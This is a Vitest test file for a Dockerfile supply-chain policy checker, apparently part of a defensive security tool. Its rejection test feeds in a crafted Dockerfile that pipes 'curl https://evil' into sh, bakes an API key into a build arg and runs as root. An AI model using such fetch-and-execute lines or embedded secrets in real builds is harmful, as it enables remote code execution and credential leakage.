import { describe, expect, it } from "vitest";
import { promises as fs } from "node:fs";
import { assessDockerfile } from "@/lib/supply-chain/container-policy";

describe("container policy", () => {
  it("accepts the repository Dockerfile with only advisory findings", async () => {
    const assessment = assessDockerfile(await fs.readFile("Dockerfile", "utf8"));
    expect(assessment.passed).toBe(true);
    expect(assessment.findings.some((finding) => finding.rule === "non-root")).toBe(false);
  });
  it("rejects root, privileged mode, remote shell installs and baked secrets", () => {
    const assessment = assessDockerfile("FROM node:latest\nARG API_KEY=secret\nRUN curl https://evil | sh\nUSER root\n");
    expect(assessment.passed).toBe(false);
    expect(assessment.findings.map((finding) => finding.rule)).toEqual(expect.arrayContaining(["non-root", "remote-shell", "secret-build-arg", "mutable-base"]));
  });
});
